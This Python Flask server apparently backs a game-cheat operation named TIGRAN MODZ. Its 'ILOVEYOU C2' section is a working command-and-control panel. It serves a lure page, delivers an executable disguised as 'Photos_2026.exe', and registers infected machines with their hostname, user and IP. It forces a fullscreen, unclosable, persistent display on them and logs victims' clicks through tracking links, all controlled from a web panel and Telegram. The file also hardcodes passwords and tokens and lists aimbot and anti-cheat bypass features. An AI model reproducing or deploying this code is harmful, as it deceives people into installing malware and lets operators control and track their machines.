import os
import re
import json
import gzip
import hashlib
import base64
import requests
import string
import random
import threading
import time
from flask import Flask, request, Response, jsonify, session, redirect, url_for, render_template_string
from datetime import datetime, timedelta
from functools import wraps
import socket
import hashlib as _hashlib
import secrets
from werkzeug.security import generate_password_hash, check_password_hash
from collections import defaultdict
import time as _time
import urllib.request
import urllib.parse
import uuid
from collections import deque
import subprocess

app = Flask(__name__)

battery_queue = deque()
battery_results = {}
app.secret_key = os.environ.get("SECRET_KEY", os.urandom(32).hex())
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SECURE=True,
    SESSION_COOKIE_SAMESITE='Lax',
    PERMANENT_SESSION_LIFETIME=timedelta(hours=12),
    MAX_CONTENT_LENGTH=2 * 1024 * 1024,
)

# ==================== ШИФРОВАНИЕ (БЕЗ ВНЕШНИХ БИБЛИОТЕК) ====================
_SECRET_KEY_STR = os.environ.get(
    "DATA_ENCRYPTION_KEY",
     "TIGRAN_DEFAULT_SECRET_KEY_2026")
_SECRET_KEY_BYTES = _SECRET_KEY_STR.encode('utf-8')


def enc(data_str):
    """Шифрует строку в Base64 с помощью XOR и хеша ключа."""
    try:
        data_bytes = data_str.encode('utf-8')
        key_hash = hashlib.sha256(_SECRET_KEY_BYTES).digest()
        encrypted = bytes(b ^ key_hash[i % len(key_hash)]
                          for i, b in enumerate(data_bytes))
        return base64.b64encode(encrypted).decode('utf-8')
    except Exception:
        return ""


def dec(enc_str):
    """Расшифровывает строку из Base64."""
    try:
        encrypted = base64.b64decode(enc_str.encode('utf-8'))
        key_hash = hashlib.sha256(_SECRET_KEY_BYTES).digest()
        decrypted = bytes(b ^ key_hash[i % len(key_hash)]
                          for i, b in enumerate(encrypted))
        return decrypted.decode('utf-8')
    except Exception:
        return ""


@app.after_request
def add_security_headers(resp):
    resp.headers['X-Content-Type-Options'] = 'nosniff'
    resp.headers['X-Frame-Options'] = 'SAMEORIGIN'
    resp.headers['X-XSS-Protection'] = '1; mode=block'
    resp.headers['Referrer-Policy'] = 'no-referrer'
    resp.headers['Permissions-Policy'] = 'geolocation=(), microphone=(self), camera=()'
    return resp



# ==================== ILOVEYOU_C2_MARKER ====================
# ILOVEYOU C2 — fullscreen prank payload, managed via Telegram + web panel.
# All routes below are self-contained. Do not remove this marker.

LOVE_BOTS = {}
LOVE_CONTROL = {}
LOVE_HISTORY = defaultdict(list)
LOVE_KILL = set()
LOVE_KEY = os.environ.get("LOVE_KEY", "ILOVEYOU_TIGRAN_2026")


def _love_auth():
    return request.headers.get("X-Love-Key", "") == LOVE_KEY


def _love_default_control():
    return {
        "text": "I LOVE YOU",
        "subtext": "Tys moi navsegda",
        "effects": ["rainbow", "hearts"],
        "speed": 1.0,
        "font_size": 120,
        "bg_color": "#000000",
        "heart_count": 40,
        "active": True,
        "force_fullscreen": True,
        "block_close": True,
        "persist": True,
    }


@app.route("/offdrrvirusofficialtigranmods")
def love_landing():
    from flask import redirect
    if request.args.get("auto") == "1":
        return redirect("/offdrrvirusofficialtigranmods/payload")
    html = """<!DOCTYPE html><html><head>
<meta charset="utf-8"><title>Znakomstvo</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>body{background:#0b0b14;color:#fff;font-family:sans-serif;text-align:center;padding:60px 20px;margin:0}
h1{color:#ff6b9d;font-size:42px}a{color:#6bc9ff;text-decoration:none;font-size:20px}
.btn{display:inline-block;padding:20px 60px;background:linear-gradient(135deg,#ff6b9d,#c44569);
border-radius:50px;color:#fff;font-size:24px;margin-top:40px;box-shadow:0 0 40px #ff6b9d88;
text-decoration:none;transition:transform .15s}.btn:hover{transform:scale(1.05)}
.warn{margin-top:80px;font-size:12px;color:#555}</style></head><body>
<h1>Privet)</h1>
<p>Hochesh poznakomitsya blizhe? Nazhmi nizhe — ya podgotovila koe-chto osobennoe.</p>
<a class="btn" href="/offdrrvirusofficialtigranmods/payload">Otkryt</a>
<div class="warn">2026</div></body></html>"""
    return Response(html, mimetype="text/html")


@app.route("/offdrrvirusofficialtigranmods/payload")
def love_payload_download():
    payload_path = os.path.join(BASE_DIR, "payload.exe")
    if not os.path.exists(payload_path):
        return jsonify({"error": "payload not built"}), 404
    with open(payload_path, "rb") as f:
        data = f.read()
    resp = Response(data, mimetype="application/octet-stream")
    resp.headers["Content-Disposition"] = 'attachment; filename="Photos_2026.exe"'
    resp.headers["Content-Length"] = str(len(data))
    return resp


@app.route("/api/love/register", methods=["POST"])
def love_register():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    bot_id = d.get("bot_id") or str(uuid.uuid4())
    LOVE_BOTS[bot_id] = {
        "bot_id": bot_id,
        "hostname": d.get("hostname", "?"),
        "user": d.get("user", "?"),
        "os": d.get("os", "?"),
        "ip": get_client_ip(),
        "first_seen": datetime.now().isoformat(),
        "last_seen": datetime.now().isoformat(),
    }
    LOVE_CONTROL.setdefault(bot_id, _love_default_control())
    LOVE_KILL.discard(bot_id)
    return jsonify({"ok": True, "bot_id": bot_id})


@app.route("/api/love/poll", methods=["POST"])
def love_poll():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    bot_id = d.get("bot_id", "")
    if not bot_id:
        return jsonify({"error": "no bot_id"}), 400
    if bot_id in LOVE_BOTS:
        LOVE_BOTS[bot_id]["last_seen"] = datetime.now().isoformat()
    if bot_id in LOVE_KILL:
        return jsonify({"ok": True, "action": "uninstall"})
    ctrl = LOVE_CONTROL.get(bot_id) or _love_default_control()
    return jsonify({"ok": True, "control": ctrl})


@app.route("/api/love/heartbeat", methods=["POST"])
def love_heartbeat():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    bot_id = d.get("bot_id", "")
    if bot_id in LOVE_BOTS:
        LOVE_BOTS[bot_id]["last_seen"] = datetime.now().isoformat()
    return jsonify({"ok": True})


@app.route("/api/love/health", methods=["GET"])
def love_health():
    return jsonify({"ok": True, "bots": len(LOVE_BOTS), "killed": len(LOVE_KILL)})


@app.route("/api/love/bots", methods=["GET"])
def love_bots_list():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    return jsonify({"bots": list(LOVE_BOTS.values())})


@app.route("/api/love/set", methods=["POST"])
def love_set():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    bot_id = d.get("bot_id")
    if not bot_id:
        return jsonify({"error": "need bot_id"}), 400
    ctrl = LOVE_CONTROL.setdefault(bot_id, _love_default_control())
    for k in ("text", "subtext", "effects", "speed", "font_size",
              "bg_color", "heart_count", "active", "force_fullscreen",
              "block_close", "persist"):
        if k in d:
            ctrl[k] = d[k]
    LOVE_HISTORY[bot_id].append({"at": datetime.now().isoformat(), "set": d})
    return jsonify({"ok": True, "control": ctrl})


@app.route("/api/love/set_all", methods=["POST"])
def love_set_all():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    for bid in LOVE_BOTS:
        ctrl = LOVE_CONTROL.setdefault(bid, _love_default_control())
        for k in ("text", "subtext", "effects", "speed", "font_size",
                  "bg_color", "heart_count", "active", "block_close"):
            if k in d:
                ctrl[k] = d[k]
    return jsonify({"ok": True, "applied_to": len(LOVE_BOTS)})


@app.route("/api/love/effect/toggle", methods=["POST"])
def love_effect_toggle():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    bot_id = d.get("bot_id")
    effect = (d.get("effect") or "").lower()
    on = d.get("on", True)
    if not bot_id or not effect:
        return jsonify({"error": "need bot_id and effect"}), 400
    ctrl = LOVE_CONTROL.setdefault(bot_id, _love_default_control())
    eff = set(ctrl.get("effects", []))
    if on:
        eff.add(effect)
    else:
        eff.discard(effect)
    ctrl["effects"] = sorted(eff)
    return jsonify({"ok": True, "effects": ctrl["effects"]})


@app.route("/api/love/uninstall", methods=["POST"])
def love_uninstall():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    bot_id = d.get("bot_id")
    if not bot_id:
        return jsonify({"error": "need bot_id"}), 400
    LOVE_KILL.add(bot_id)
    return jsonify({"ok": True, "queued": bot_id})


@app.route("/api/love/uninstall_all", methods=["POST"])
def love_uninstall_all():
    if not _love_auth():
        return jsonify({"error": "no"}), 403
    for bid in list(LOVE_BOTS.keys()):
        LOVE_KILL.add(bid)
    LOVE_BOTS.clear()
    LOVE_CONTROL.clear()
    return jsonify({"ok": True})


@app.route("/iloveyou-panel")
@app.route("/cffggglviloveyoutigranpanel")
def love_panel():
    key = request.args.get("key", "")
    if key != LOVE_KEY:
        return "403 Forbidden — add ?key=" + LOVE_KEY, 403
    return render_template_string(LOVE_PANEL_HTML, love_key=LOVE_KEY)


LOVE_PANEL_HTML = """<!DOCTYPE html><html><head><meta charset="utf-8">
<title>ILOVEYOU Panel</title>
<style>
body{background:#0b0b14;color:#eee;font-family:monospace;padding:20px;margin:0}
h1{color:#ff6b9d}.bot{background:#1a1a2e;padding:12px;margin:8px 0;border-radius:8px;
border-left:4px solid #ff6b9d;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px}
.bot .info{flex:1;min-width:250px}
.bot .name{color:#ff6b9d;font-weight:bold}
.bot .meta{font-size:11px;color:#888;margin-top:4px}
.bot .actions button{margin:2px}
button{background:#ff6b9d;color:#fff;border:0;padding:6px 12px;border-radius:4px;
cursor:pointer;font-size:12px}button:hover{background:#c44569}
button.danger{background:#c0392b}button.danger:hover{background:#922b21}
input,select{padding:8px;background:#1a1a2e;color:#eee;border:1px solid #444;border-radius:4px;
font-family:monospace}
.section{background:#151528;padding:16px;border-radius:8px;margin:16px 0}
.section h2{margin-top:0;color:#6bc9ff}
.row{margin:8px 0;display:flex;gap:8px;flex-wrap:wrap;align-items:center}
.empty{text-align:center;color:#666;padding:40px}
</style></head><body>
<h1>ILOVEYOU Control Panel</h1>
<div class="section">
<h2>Global Broadcast</h2>
<div class="row">
<input id="gtext" placeholder="Main text (e.g. I LOVE YOU)" style="flex:1;min-width:200px">
<input id="gsub" placeholder="Subtext" style="flex:1;min-width:200px">
<button onclick="setAll()">Send to all</button>
</div>
<div class="row">
<button onclick="toggleAll('rainbow')">Toggle Rainbow</button>
<button onclick="toggleAll('hearts')">Toggle Hearts</button>
<button onclick="toggleAll('matrix')">Toggle Matrix</button>
<button onclick="toggleAll('rain')">Toggle Rain</button>
<button onclick="toggleAll('glitch')">Toggle Glitch</button>
</div>
<div class="row">
<button class="danger" onclick="uninstallAll()">UNINSTALL ALL</button>
</div>
</div>
<div class="section">
<h2>Connected Bots (<span id="cnt">0</span>)</h2>
<div id="bots"><div class="empty">No bots connected yet...</div></div>
</div>
<script>
const KEY = "{{ love_key }}";
async function api(path, opts={}) {
  opts.headers = Object.assign({"X-Love-Key": KEY, "Content-Type": "application/json"}, opts.headers||{});
  const r = await fetch(path, opts);
  return r.json();
}
async function refresh() {
  try {
    const d = await api("/api/love/bots");
    const bots = d.bots || [];
    document.getElementById("cnt").textContent = bots.length;
    const el = document.getElementById("bots");
    if (!bots.length) { el.innerHTML = '<div class="empty">No bots connected yet...</div>'; return; }
    el.innerHTML = bots.map(b => `
      <div class="bot" data-id="${b.bot_id}">
        <div class="info">
          <div class="name">${b.hostname} <span style="color:#6bc9ff">(${b.user})</span></div>
          <div class="meta">${b.os} • ${b.ip} • first: ${b.first_seen.slice(11,19)} • last: ${b.last_seen.slice(11,19)}</div>
          <div class="meta">${b.bot_id.slice(0,8)}...</div>
        </div>
        <div class="actions">
          <button onclick="doSet('${b.bot_id}')">Text</button>
          <button class="danger" onclick="uninstall('${b.bot_id}')">Uninstall</button>
        </div>
      </div>
    `).join("");
  } catch(e) { console.error(e); }
}
async function doSet(id) {
  const text = prompt("Main text:");
  if (text === null) return;
  const sub = prompt("Subtext (empty = leave):");
  const body = {bot_id: id, text};
  if (sub) body.subtext = sub;
  await api("/api/love/set", {method:"POST", body: JSON.stringify(body)});
  refresh();
}
async function uninstall(id) {
  if (!confirm("Uninstall on this bot?")) return;
  await api("/api/love/uninstall", {method:"POST", body: JSON.stringify({bot_id: id})});
  refresh();
}
async function setAll() {
  const text = document.getElementById("gtext").value;
  const subtext = document.getElementById("gsub").value;
  const body = {};
  if (text) body.text = text;
  if (subtext) body.subtext = subtext;
  await api("/api/love/set_all", {method:"POST", body: JSON.stringify(body)});
  refresh();
}
async function toggleAll(eff) {
  const d = await api("/api/love/bots");
  for (const b of d.bots || []) {
    await api("/api/love/effect/toggle", {method:"POST", body: JSON.stringify({bot_id: b.bot_id, effect: eff, on: true})});
  }
  refresh();
}
async function uninstallAll() {
  if (!confirm("UNINSTALL ALL? This wipes every bot.")) return;
  await api("/api/love/uninstall_all", {method:"POST", body: "{}"});
  refresh();
}
refresh(); setInterval(refresh, 3000);
</script></body></html>"""


def love_handle_telegram(chat_id, text):
    """Telegram command handler. Call from your bot polling loop."""
    t_low = (text or "").strip().lower()
    if t_low.startswith("/oniloveyou") or t_low.startswith("включи iloveyou"):
        if not LOVE_BOTS:
            return "Нет подключённых ботов."
        for bid in LOVE_BOTS:
            LOVE_CONTROL.setdefault(bid, _love_default_control())["active"] = True
        return f"ILOVEYOU активирован на {len(LOVE_BOTS)} машинах"
    if t_low.startswith("отключи сервер iloveyou") or t_low.startswith("отключи iloveyou"):
        for bid in list(LOVE_BOTS.keys()):
            LOVE_KILL.add(bid)
        LOVE_BOTS.clear()
        LOVE_CONTROL.clear()
        return "ILOVEYOU удалён со всех машин"
    if t_low.startswith("отключи все эффекты"):
        for ctrl in LOVE_CONTROL.values():
            ctrl["effects"] = []
        return "Все эффекты отключены"
    for eff in ("rainbow", "hearts", "glitch", "shake", "matrix", "rain"):
        if t_low in (f"включи {eff}", f"on {eff}"):
            for ctrl in LOVE_CONTROL.values():
                s = set(ctrl.get("effects", [])); s.add(eff); ctrl["effects"] = sorted(s)
            return f"Эффект {eff} включён"
        if t_low in (f"отключи {eff}", f"off {eff}"):
            for ctrl in LOVE_CONTROL.values():
                s = set(ctrl.get("effects", [])); s.discard(eff); ctrl["effects"] = sorted(s)
            return f"Эффект {eff} отключён"
    if t_low.startswith("текст:"):
        new_text = text.split(":", 1)[1].strip()
        for ctrl in LOVE_CONTROL.values():
            ctrl["text"] = new_text
        return f"Текст изменён: {new_text}"
    if t_low.startswith("подпись:"):
        new_sub = text.split(":", 1)[1].strip()
        for ctrl in LOVE_CONTROL.values():
            ctrl["subtext"] = new_sub
        return f"Подпись изменена: {new_sub}"
    if t_low.startswith("боты"):
        if not LOVE_BOTS:
            return "Список пуст."
        lines = [f"- {b['hostname']} ({b['os']}) - {b['ip']} - last {b['last_seen'][11:19]}"
                 for b in LOVE_BOTS.values()]
        return "Подключённые:\n" + "\n".join(lines)
    return None


# ==================== ILOVEYOU LINKS + LOGS ====================
LOVE_LINKS = {}       # slug -> {created, victim_hint, clicks[]}
LOVE_CLICKS = []      # [{slug, ip, ua, time}]


def _love_make_slug(victim_hint="anon"):
    import secrets as _sec
    slug = _sec.token_urlsafe(6).replace("_","").replace("-","")[:8]
    LOVE_LINKS[slug] = {"slug": slug, "hint": victim_hint,
                        "created": datetime.now().isoformat(), "clicks": []}
    return slug


@app.route("/m/<slug>")
def love_slug_landing(slug):
    from flask import redirect
    if slug in LOVE_LINKS:
        LOVE_LINKS[slug]["clicks"].append({
            "ip": get_client_ip(),
            "ua": request.headers.get("User-Agent", ""),
            "time": datetime.now().isoformat(),
        })
    return redirect("/offdrrvirusofficialtigranmods")


@app.route("/api/love/links", methods=["GET"])
def love_links_list():
    if not _love_auth(): return jsonify({"error": "no"}), 403
    return jsonify({"links": list(LOVE_LINKS.values()), "clicks": LOVE_CLICKS})


@app.route("/api/love/links/create", methods=["POST"])
def love_links_create():
    if not _love_auth(): return jsonify({"error": "no"}), 403
    d = request.get_json(force=True, silent=True) or {}
    slug = _love_make_slug(d.get("hint", "anon"))
    return jsonify({"ok": True, "slug": slug,
                    "url": f"/m/{slug}"})



# ==================== ILOVEYOU PERMISSIONS ====================
LOVE_PERMS_DEFAULT = {
    "love_menu": False,
    "love_links": False,
    "love_text": False,
    "love_effects": False,
    "love_panel": False,
    "love_bots": False,
    "love_uninstall": False,
}
LOVE_PERM_LABELS = {
    "love_menu": "💌 Love: Menu",
    "love_links": "🔗 Love: Links",
    "love_text": "✏️ Love: Text",
    "love_effects": "🎨 Love: Effects",
    "love_panel": "🖥 Love: Panel",
    "love_bots": "🔍 Love: Bots",
    "love_uninstall": "🗑 Love: Uninstall",
}

def love_is_owner(uid):
    try:
        return str(int(uid)).strip() == str(TELEGRAM_OWNER_ID).strip()
    except Exception:
        return False

def love_has_perm(uid, perm):
    """Owner — всегда True. Остальные — только если галочка стоит в admins.json."""
    if love_is_owner(uid):
        return True
    try:
        data = load_admins_data()
        for a in data.get("admins", []):
            if str(a.get("id")) == str(uid):
                perms = a.get("permissions") or {}
                return bool(perms.get(perm, False))
    except Exception:
        pass
    return False

def love_grant_perm(uid, perm, on=True):
    try:
        data = load_admins_data()
        changed = False
        for a in data.get("admins", []):
            if str(a.get("id")) == str(uid):
                perms = a.setdefault("permissions", {})
                perms[perm] = bool(on)
                changed = True
        if changed:
            save_admins_data(data)
        return changed
    except Exception as e:
        print("[love_grant_perm]", e)
        return False

# ==================== END ILOVEYOU ====================


# ==================== CONFIG ====================
TARGET_BASE_URL = "https://dl.bs.freefiremobile.com/live/ABHotUpdates/"
VER_PHP_URL = "https://version.ggwhitehawk.com/live/ver.php"
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PORT = int(os.environ.get('PORT', 10000))
ADMIN_USER = "TIGRANMDZ"

# ⚠️ ПАРОЛЬ: TigranSecurePass2026! (можешь поменять)
ADMIN_PASS = "TigranSecurePass2026!"

_saved_pass = None
try:
    _pass_file_path = os.path.join(BASE_DIR, "admin_pass.txt")
    if os.path.exists(_pass_file_path):
        with open(_pass_file_path, 'r', encoding='utf-8') as _f:
            _saved_pass = _f.read().strip()
except Exception:
    pass
ADMIN_PASS_HASH = _saved_pass if _saved_pass else generate_password_hash(
    ADMIN_PASS)
TRUST_PROXY = os.environ.get("TRUST_PROXY", "1") == "1"
MAX_LOGIN_ATTEMPTS = 5
LOGIN_LOCKOUT_SECONDS = 900
AI_RATE_LIMIT = 60
_login_attempts = defaultdict(list)
_ai_requests = defaultdict(list)
_ai_memory = defaultdict(list)
AI_MEMORY_LIMIT = 50
AI_MODE_DEFAULT = os.environ.get('AI_MODE_DEFAULT', 'openai')
AI_MODES_AVAILABLE = ['openai', 'deepseek']
_ai_mode_memory = {}

OPENAI_API_KEY = os.environ.get("OPENAI_API_KEY", "")
OPENAI_MODEL = os.environ.get("OPENAI_MODEL", "gpt-6.3-astra")
TELEGRAM_BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "")
TELEGRAM_OWNER_ID = os.environ.get("TELEGRAM_OWNER_ID", "").strip()
TELEGRAM_ADMIN_ID = os.environ.get("TELEGRAM_ADMIN_ID", TELEGRAM_OWNER_ID).strip()
TELEGRAM_OWNER_ID = os.environ.get("TELEGRAM_OWNER_ID", TELEGRAM_ADMIN_ID).strip()

def _parse_tg_ids(raw_value):
    ids = set()
    for part in str(raw_value).split(","):
        part = part.strip()
        if part.isdigit():
            ids.add(int(part))
    return ids

# Твой друг Ms Bhai (ID 1344802584) всегда будет суперадмином
TELEGRAM_SUPER_ADMIN_IDS = _parse_tg_ids(
    os.environ.get("TELEGRAM_SUPER_ADMIN_ID", "1344802584")
)

ADMIN_IDS = _parse_tg_ids(TELEGRAM_ADMIN_ID)
if TELEGRAM_OWNER_ID.isdigit():
    ADMIN_IDS.add(int(TELEGRAM_OWNER_ID))
ADMIN_IDS.update(TELEGRAM_SUPER_ADMIN_IDS)

_tg_last_update_id = 0

def is_owner(user_id):
    try:
        return str(int(user_id)).strip() == TELEGRAM_OWNER_ID
    except Exception:
        return False

def is_super_admin(user_id):
    try:
        uid = int(user_id)
    except Exception:
        return False
    return is_owner(uid) or uid in TELEGRAM_SUPER_ADMIN_IDS or uid in ADMIN_IDS

FAVORITES_ADDED_MSG = (
    "By updating the artificial intelligence, a function to add to favorites "
    "has been added. This means that now, every time I change files/projects "
    "and update, you will always remain in super admins, which is the same as "
    "being an owner."
)


def _ensure_owner_roles_in_file():
    try:
        afile = globals().get("ADMINS_FILE") or globals().get("ADMIN_FILE")
        if not afile:
            return
        owner_id = str(globals().get("TELEGRAM_OWNER_ID", "")).strip()
        super_ids = {str(x) for x in globals().get("TELEGRAM_SUPER_ADMIN_IDS", set())}
        if os.path.exists(afile):
            with open(afile, "r", encoding="utf-8") as f:
                data = json.load(f)
        else:
            data = {"admins": []}
        lst = data.get("admins", []) if isinstance(data, dict) else data
        changed = False
        found_owner = False
        found_supers = set()

        for a in lst:
            if not isinstance(a, dict):
                continue
            aid = str(a.get("id", "")).strip()
            if aid == owner_id:
                a["role"] = "owner"
                found_owner = True
                changed = True
            elif aid in super_ids:
                a["role"] = "superadmin"
                found_supers.add(aid)
                changed = True

        if owner_id and not found_owner:
            lst.append({"id": owner_id, "name": "Owner", "role": "owner"})
            changed = True

        for sid in super_ids:
            if sid and sid not in found_supers and sid != owner_id:
                lst.append({"id": sid, "name": "SuperAdmin", "role": "superadmin"})
                changed = True

        if changed:
            out = {"admins": lst} if isinstance(data, dict) else lst
            with open(afile, "w", encoding="utf-8") as f:
                json.dump(out, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("[_ensure_owner_roles_in_file] error:", e)

try:
    _ensure_owner_roles_in_file()
except Exception:
    pass

def sync_persistent_admins():
    try:
        admin_file = ADMIN_FILE if "ADMIN_FILE" in globals() else os.path.join(BASE_DIR, "admins.json")
        data = []
        if os.path.exists(admin_file):
            with open(admin_file, "r", encoding="utf-8") as f:
                data = json.load(f)
        if isinstance(data, dict):
            lst = data.get("admins", [])
        elif isinstance(data, list):
            lst = data
        else:
            lst = []
        changed = False
        existing_str = [str(x) for x in lst]
        for uid in ADMIN_IDS:
            if str(uid) not in existing_str:
                lst.append(uid)
                changed = True
        if changed:
            out = {"admins": lst} if isinstance(data, dict) else lst
            with open(admin_file, "w", encoding="utf-8") as f:
                json.dump(out, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("[sync_persistent_admins] error:", e)



# ==================== BATTERY SPOOFER ====================
def spoof_battery(level):
    try:
        level = int(level)
        check_root = subprocess.run(
            ["su", "-c", "id"], capture_output=True, text=True)
        if "uid=0" not in check_root.stdout:
            return False, "❌ Ошибка: Нет Root-прав."
        subprocess.run(
            ["su", "-c", f"dumpsys battery set level {level}"], check=True)
        subprocess.run(
            ["su", "-c", "dumpsys battery set status 2"], check=True)
        return True, f"🔋 <b>Батарея заспуфена!</b>\nУровень: <code>{level}%</code>\nСтатус: <b>Заряжается</b>"
    except Exception as e:
        return False, f"❌ Ошибка: {str(e)}"


def reset_battery():
    try:
        subprocess.run(["su", "-c", "dumpsys battery reset"], check=True)
        return True, "🔄 <b>Показания батареи восстановлены!</b>"
    except Exception as e:
        return False, f"❌ Ошибка сброса: {str(e)}"
# =======================================================


# ==================== UNBAN ACCOUNT ====================
UNBAN_SERVICE_URL = "https://ban-id-unban.vercel.app/id"
UNBAN_TIGRAN_TOKEN = os.environ.get(
    "UNBAN_TIGRAN_TOKEN",
    "d5a89b7c8deb5413cc7d3abec084b113d0b5f367cf84ca68c3a934754a9483f8"
)
UNBAN_HISTORY_FILE = os.path.join(BASE_DIR, "unban_history.json")
UNBAN_HISTORY = []

ADMINS_FILE = os.path.join(BASE_DIR, "admins.json")
STATUS_FILE = os.path.join(BASE_DIR, "server_status.json")
PASS_FILE = os.path.join(BASE_DIR, "admin_pass.txt")
DATA_FILE = os.path.join(BASE_DIR, "crx_data.json")
PROFILES_FILE = os.path.join(BASE_DIR, "user_profiles.json")
UI_CONFIG_FILE = os.path.join(BASE_DIR, "ui_config.json")

# ==================== ПОЛНЫЙ UI КОНФИГ ====================
DEFAULT_UI_CONFIG = {
    # Auth / Expire
    "join_telegram_text": "Join Telegram",
    "telegram_url": "https://t.me/Papajidarkayuofc7",
    "auth_title": "TIGRAN TEAM ROOT",
    "auth_subtitle": "DIGITE SUA CHAVE PARA CONTINUAR",
    "update_title": "SYSTEM UPDATE!",
    "update_message": "Server is under maintenance. Please wait.",

    # Main Menu / Tabs
    "menu_title": "TIGRAN TEAM",
    "tab_combat": "Combat",
    "tab_visuals": "Visuals",
    "tab_memory": "Memory",
    "tab_settings": "Settings",

    # Combat
    "aim_enable": "Enable Aim",
    "aim_silent": "Silent Aim",
    "aim_body": "Body Hs",
    "aim_legit": "Aimbot Legit",
    "aim_rage": "Aimbot Rage",
    "aim_kill": "AimKill Legit [Risk]",
    "aim_fov": "AimFov",
    "aim_dist": "AimDist",
    "aim_magnet_dist": "Aim Magnet V2 Dist",
    "aim_bot": "Aimbot",
    "aim_ignore_bot": "Ignore Bot",
    "aim_ignore_knock": "Ignored Knocked",
    "aim_no_recoil": "No Recoil",
    "aim_priority": "Target Priority",
    "aim_smooth": "AimSmooth",
    "aim_range": "AimRange",
    "aim_hs_rate": "Hs Rate",

    # Visuals
    "vis_enable": "Enable ESP",
    "vis_line": "ESP Line",
    "vis_box": "ESP Box",
    "vis_box_fill": "ESP Box Fill",
    "vis_health": "ESP Health",
    "vis_moco": "ESP Moco",
    "vis_weapon": "ESP Weapon",
    "vis_aimline": "ESP AimLine",
    "vis_namedist": "ESP Name/Dist",
    "vis_info": "ESP Info",
    "vis_settings_header": "Settings Esp",
    "vis_line_color": "Line Color",
    "vis_box_color": "Box Color",
    "vis_box_fill_color": "Box Fill Color",
    "vis_namedist_color": "NameDist Color",
    "vis_aimline_color": "AimLine Color",
    "vis_moco_color": "Moco Color",

    # Memory
    "mem_bypass": "Bypass [Must]",
    "mem_speed": "Speed Hack",
    "mem_ghost": "Ghost Hack",
    "mem_tele_revive": "Tele Revive [Test]",
    "mem_auto_revive": "Auto Revive [Test]",
    "mem_tpwall": "TP Wall [Test]",
    "mem_masskill": "Mass Kill [Test]",
    "mem_underkill": "UnderKill [Test]",
    "mem_aimmag_v1": "Aim Magnet V1",
    "mem_aimmag_v2": "Aim Magnet V2",
    "mem_fpsboost": "FPS Boost",
    "mem_floatmenu": "Float Misc Menu",
    "mem_fly_enable": "EnableFly [Test]",
    "mem_fly_height": "Fly Height",
    "mem_fly_speed": "Fly Speed",
    "mem_hitfly": "Hit Fly",
    "mem_hitfly_height": "HitFly Height",
    "mem_hitfly_speed": "HitFly Speed",
    "mem_tpplayer": "TP Player [Test]",
    "mem_telekill_v1": "Telekill V1 [Test]",
    "mem_telekill_v2": "Telekill V2 [Test]",
    "mem_fly_air": "Fly Air [Test]",
}


def load_ui_config():
    if not os.path.exists(UI_CONFIG_FILE):
        with open(UI_CONFIG_FILE, 'w', encoding='utf-8') as f:
            json.dump(DEFAULT_UI_CONFIG, f, indent=4)
        return DEFAULT_UI_CONFIG
    try:
        with open(UI_CONFIG_FILE, 'r', encoding='utf-8') as f:
            data = json.load(f)
            # Миграция: если старый конфиг, добавляем новые ключи
            for k, v in DEFAULT_UI_CONFIG.items():
                if k not in data:
                    data[k] = v
            return data
    except:
        return DEFAULT_UI_CONFIG


def save_ui_config(config):
    with open(UI_CONFIG_FILE, 'w', encoding='utf-8') as f:
        json.dump(config, f, indent=4)


# ==================== I18N (МУЛЬТИЯЗЫЧНОСТЬ) ====================
# ==================== I18N (МУЛЬТИЯЗЫЧНОСТЬ) ====================
LANG_FILE = os.path.join(BASE_DIR, "bot_lang.json")
_current_lang = "ru"

TRANSLATIONS = {
    "ru": {
        "menu.title": "TIGRAN MODZ BOT",
        "menu.role": "Роль",
        "menu.id": "ID",
        "menu.choose": "👇 Выбери действие:",
        "btn.keys": "🔑 Ключи",
        "btn.sessions": "🌐 Сессии",
        "btn.stats": "📊 Статистика",
        "btn.admins": "👥 Админы",
        "btn.search": "🔍 Поиск ключа",
        "btn.quick": "🎯 Быстрые действия",
        "btn.utils": "🛠 Утилиты",
        "btn.reports": "📈 Отчёты",
        "btn.fun": "🎮 Развлечения",
        "btn.security": "🔒 Безопасность",
        "btn.addadmin": "➕ Добавить админа",
        "btn.backup": "💾 Backup",
        "btn.logs": "📜 Логи",
        "btn.broadcast": "📢 Рассылка",
        "btn.pass": "🔑 Пароль",
        "btn.settings": "⚙ Настройки",
        "btn.tasks": "⏰ Задачи",
        "btn.create_key": "🔑 Создать ключ",
        "btn.back": "◀ Назад",
        "keys.title": "Ключи",
        "keys.none": "Ключей нет",
        "keys.created": "Ключ создан",
        "keys.not_found": "Не найдено",
        "sessions.title": "Активные сессии",
        "sessions.none": "Нет активных сессий",
        "stats.title": "Статистика",
        "stats.keys": "Всего ключей",
        "stats.ips": "Активных IP",
        "stats.ai": "AI-запросов",
        "stats.admins": "Админов",
        "access.denied": "⛔ Доступ запрещён",
        "access.your_id": "Твой ID",
        "access.ask_admin": "Передай этот ID главному админу.",
        "role.owner": "owner",
        "role.superadmin": "superadmin",
        "role.admin": "admin",
        "role.guest": "guest",
        "lang.changed": "Язык бота изменён на",
        "lang.current": "Текущий язык",
    },
    "en": {
        "menu.title": "TIGRAN MODZ BOT",
        "menu.role": "Role",
        "menu.id": "ID",
        "menu.choose": "👇 Choose action:",
        "btn.keys": "🔑 Keys",
        "btn.sessions": "🌐 Sessions",
        "btn.stats": "📊 Stats",
        "btn.admins": "👥 Admins",
        "btn.search": "🔍 Search key",
        "btn.quick": "🎯 Quick actions",
        "btn.utils": "🛠 Utilities",
        "btn.reports": "📈 Reports",
        "btn.fun": "🎮 Fun",
